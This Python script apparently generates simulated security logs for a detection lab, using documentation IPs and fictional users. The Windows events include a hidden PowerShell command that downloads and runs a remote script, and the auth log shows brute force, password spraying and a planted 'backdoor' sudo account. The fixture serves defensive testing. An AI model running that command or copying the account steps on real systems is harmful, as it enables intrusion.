#!/usr/bin/env python3
"""Generate SIMULATED sample logs (deterministic). All IPs are RFC 5737 documentation ranges or RFC 1918
private lab addresses; all identities are fictional. Nothing here is real customer data."""
import json
from pathlib import Path

OUT = Path(__file__).resolve().parent.parent / "sample-data"
D = "Dec 09"


def w(rel, lines):
    p = OUT / rel
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text("\n".join(lines) + "\n")
    print(f"{rel}: {len(lines)} lines")


# ---- Linux auth (SIMULATED) ----
L = []
L.append(f"{D} 09:00:12 server01 sshd[1001]: Accepted publickey for alice from 10.0.0.21 port 51012 ssh2")
L.append(f"{D} 09:05:40 server01 sudo: alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/apt update")
L.append(f"{D} 09:30:02 server01 CRON[2100]: pam_unix(cron:session): session opened for user root")
L.append(f"{D} 09:40:11 server01 sshd[1002]: Failed password for alice from 10.0.0.21 port 51100 ssh2")  # one typo: benign
L.append(f"{D} 09:40:19 server01 sshd[1003]: Accepted password for alice from 10.0.0.21 port 51101 ssh2")
for i in range(12):  # brute force
    s = i * 10
    L.append(f"{D} 10:15:{s // 1 % 60:02d} server01 sshd[{3000 + i}]: Failed password for {'admin' if i % 2 else 'root'} from 203.0.113.50 port {40000 + i} ssh2")
L.append(f"{D} 10:17:30 server01 sshd[3100]: Accepted password for admin from 203.0.113.50 port 40100 ssh2")
L.append(f"{D} 10:18:05 server01 sudo: admin : TTY=pts/1 ; PWD=/home/admin ; USER=root ; COMMAND=/bin/bash")
L.append(f"{D} 10:19:00 server01 useradd[3200]: new user: name=backdoor, UID=1005, GID=1005, home=/home/backdoor")
L.append(f"{D} 10:19:30 server01 usermod[3201]: add 'backdoor' to group 'sudo'")
for i, u in enumerate(["bob", "carol", "dave", "erin", "frank", "gina"]):  # spray across accounts
    L.append(f"{D} 11:00:{i * 5:02d} server01 sshd[{4000 + i}]: Failed password for invalid user {u} from 198.51.100.23 port {42000 + i} ssh2")
L.append("this line is deliberately malformed and should be quarantined")
w("linux/auth_simulated.log", L)

# ---- Windows Security (SIMULATED) ----
def win(eid, t, **k):
    return json.dumps({"EventID": eid, "TimeCreated": f"2026-12-09T{t}Z", "Computer": "WS01", **k}, sort_keys=True)

W = [win(4624, "09:01:00", TargetUserName="alice", IpAddress="10.0.0.21", LogonType="2")]
W += [win(4625, f"10:30:{i * 3:02d}", TargetUserName="svc_backup", IpAddress="198.51.100.7", LogonType="3") for i in range(12)]
W.append(win(4625, "10:35:00", TargetUserName="olduser", IpAddress="198.51.100.7", SubStatus="0xC0000072"))
W.append(win(4624, "10:36:00", TargetUserName="svc_backup", IpAddress="198.51.100.7", LogonType="3"))
W.append(win(4104, "10:40:00", TargetUserName="svc_backup", ScriptBlockText="powershell -nop -w hidden -enc SQBFAFgA; IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.200/p.ps1')"))
W.append(win(4104, "10:41:00", TargetUserName="alice", ScriptBlockText="Get-ChildItem C:\\Reports | Sort-Object Length"))
W.append(win(4732, "10:42:00", TargetUserName="mallory", GroupName="Administrators"))
W.append(win(1116, "10:45:00", Message="Malware detected: Trojan:Win32/Simulated (EICAR test)"))
w("windows/security_simulated.jsonl", W)

# ---- Firewall (SIMULATED) ----
F = [f"2026-12-09T09:{i:02d}:00Z host=fw01 action=allow proto=tcp src=10.0.0.{20 + i % 5} dst=192.0.2.10 dpt=443 bytes={1000 + i * 37}" for i in range(20)]
F += [f"2026-12-09T12:00:{i:02d}Z host=fw01 action=deny proto=tcp src=192.0.2.99 dst=10.0.0.5 dpt={1000 + i * 7}" for i in range(20)]
F += [f"2026-12-09T13:{i // 60:02d}:{i % 60:02d}Z host=fw01 action=deny proto=tcp src=192.0.2.88 dst=10.0.0.5 dpt=23" for i in range(60)]
w("firewall/firewall_simulated.log", F)

# ---- Network device (SIMULATED) ----
N = [f"2026-12-09T09:{i:02d}:30Z host=sw01 action=accept proto=udp src=10.0.0.{30 + i % 4} dst=10.0.0.53 dpt=53 bytes={80 + i}" for i in range(30)]
w("network/network_simulated.log", N)
